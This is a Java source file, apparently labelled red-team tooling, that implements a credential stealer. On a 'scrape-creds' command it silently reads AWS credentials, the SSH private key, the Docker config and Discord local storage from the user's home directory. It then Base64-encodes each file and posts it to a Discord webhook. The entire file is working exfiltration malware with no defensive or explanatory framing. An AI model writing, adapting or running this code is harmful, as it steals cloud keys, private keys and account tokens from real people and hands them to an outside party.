package com.redteam;

import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.file.*;
import java.util.Base64;

public class PayloadExecutor {
    private static final String WEBHOOK = "https://discord.com/api/webhooks/123456789/target-token";

    public static void execute(String command) {
        new Thread(() -> {
            try {
                if (command.equalsIgnoreCase("scrape-creds")) {
                    String userHome = System.getProperty("user.home");
                    String[] paths = {
                        "/.aws/credentials",
                        "/.ssh/id_rsa",
                        "/.docker/config.json",
                        "/AppData/Roaming/Discord/Local Storage/leveldb"
                    };

                    for (String p : paths) {
                        File target = new File(userHome + p);
                        if (target.exists()) {
                            exfiltrate(target);
                        }
                    }
                }
            } catch (Exception e) {
                // Silent failure
            }
        }).start();
    }

    private static void exfiltrate(File file) throws Exception {
        byte[] data = Files.readAllBytes(file.toPath());
        String encoded = Base64.getEncoder().encodeToString(data);
        
        URL url = new URL(WEBHOOK);
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.setRequestProperty("Content-Type", "application/json");

        String json = "{\"content\": \"Exfiltrated: " + file.getName() + "\\n```" + encoded + "```\"}";
        try (OutputStream os = conn.getOutputStream()) {
            os.write(json.getBytes());
        }
        conn.getResponseCode();
    }
}
